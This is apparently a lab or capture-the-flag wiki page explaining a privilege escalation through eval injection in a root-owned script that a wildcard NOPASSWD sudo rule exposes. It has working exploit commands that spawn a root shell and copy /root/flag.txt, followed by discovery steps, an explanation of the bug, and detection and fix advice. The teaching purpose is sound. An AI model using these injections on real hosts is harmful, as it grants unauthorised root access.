# C03 · Station E — `eval` injection in a sudo'd script · ★★★☆

> **Chapter:** [[Chapter-03-Overview]] · **Next:** [[Chapter-04-Overview]]
> **Host:** `hollow-dmz-01` (`target-sudo`) · **Target:** `/opt/admin/add-contact.sh` (root-owned, 0755) under NOPASSWD sudo
> **The bug:** the sudoers rule ends in `*` (any argv); the script feeds `$1` into `eval`, which re-parses it — a shell metacharacter becomes root code.

The script is locked down (`0755 root`) — you can only feed it argv. That's enough. Sudo's mirror of [[C01-Station-D-Command-Injection]]: there a SUID C program handed argv to `system()`; here a sudo'd bash script hands it to `eval`. Same CWE-78.

---

## 1. Exploit — do this first

```bash
labuser1@target-sudo:~$ sudo /opt/admin/add-contact.sh 'bob; /bin/bash'
Added: bob
root@target-sudo:/home/labuser1# id
uid=0(root) gid=0(root) groups=0(root)
root@target-sudo:/home/labuser1# cat /root/flag.txt
R2R{sud0_rules_rules_everything_around_me}
```

| Token | What it does |
|---|---|
| `'bob; /bin/bash'` | Single-quoted so **your** shell passes it as one argv entry; the `;` is plain text to you. |
| `NAME=$1` (in script) | `NAME` becomes the literal `bob; /bin/bash`. |
| `eval "echo Added: $NAME"` | Pass 1 expands → `echo Added: bob; /bin/bash`; pass 2 re-parses it as **two** commands. |
| `/bin/bash` | The second command — runs as root, because the script is already root. |

One-shot (no TTY), the self-test's pattern:
```bash
sudo /opt/admin/add-contact.sh 'x; cp /root/flag.txt /tmp/flag; chmod 644 /tmp/flag'; cat /tmp/flag
```

---

## 2. How you find it

```bash
labuser1@target-sudo:~$ sudo -l
    (ALL) NOPASSWD: /opt/admin/add-contact.sh *
labuser1@target-sudo:~$ cat /opt/admin/add-contact.sh
#!/bin/bash
# add a contact to the list -- runs as root via sudo
# usage: /opt/admin/add-contact.sh <name>
NAME=$1
eval "echo Added: $NAME"
echo "$NAME" >> /opt/admin/contacts.txt 2>/dev/null
labuser1@target-sudo:~$ ls -la /opt/admin/add-contact.sh
-rwxr-xr-x 1 root root ... /opt/admin/add-contact.sh    # 0755 — not writable
```

The trailing `*` forwards any argv verbatim; `eval "…$NAME…"` is the one fatal line.

---

## 3. Why it works

The `*` in the rule means "any arguments", so sudo forwards your argv untouched after `setuid(0); setgid(0); execve(script, …)`. `eval` is a shell parser applied to data: `NAME=$1; eval "echo Added: $NAME"` inlines your value into a string (pass 1), then re-parses that string as a fresh command line (pass 2). A `;` (or `&&`, backtick, `$(…)`, `|`) in your value gains shell meaning on the second parse, and whatever it spawns inherits the script's root.

---

## 4. Pitfalls

- **Quote the whole injection** — `sudo … bob; /bin/bash` with no quotes makes *your* shell run `/bin/bash` as labuser1; sudo only ever sees `bob`. Use `'bob; /bin/bash'`.
- **Interactive shells die without a TTY** — use the one-shot `cp` payload instead.
- **Double quotes don't help** — `"…$NAME…"` still expands `$NAME` before `eval` parses it. Only keeping the value out of a parser (`printf '%s\n' "$NAME"`) is safe.
- **`eval` isn't the only culprit** — `sh -c` / `bash -c` on interpolated data, backticks, and `$(…)` are the same bug.

---

## 5. Detect & fix

- **Detect:** pull every path from sudoers rules and grep each script for `eval`, `sh -c` / `bash -c` on interpolated data, backticks, and `$(…)`; gate `/opt/admin` scripts with `shellcheck` in CI. The exact pipeline is in [[Blue-Team-Playbook]].
- **Fix:** remove the `eval` — use `printf '%s\n' "$NAME"` plus an allowlist regex (`^[A-Za-z0-9._ -]+$`); narrow the sudoers spec by dropping the trailing `*`. See [[Blue-Team-Playbook]].

---

## 6. What you learned

- argv is not a string until `eval` makes it one — the dangerous shape is "interpolate user data into a string, then hand that string to a shell parser."
- The safe shape is "pass user data as argv, never as text to be parsed"; allowlist, don't blocklist.
- Same root cause as [[C01-Station-D-Command-Injection]] — unsanitised argv into a shell call inside a privileged process; different language, same CWE-78.

> Next: [[Chapter-04-Overview]] · Related: [[C01-Station-D-Command-Injection]] · [[Glossary]] · [[Blue-Team-Playbook]]
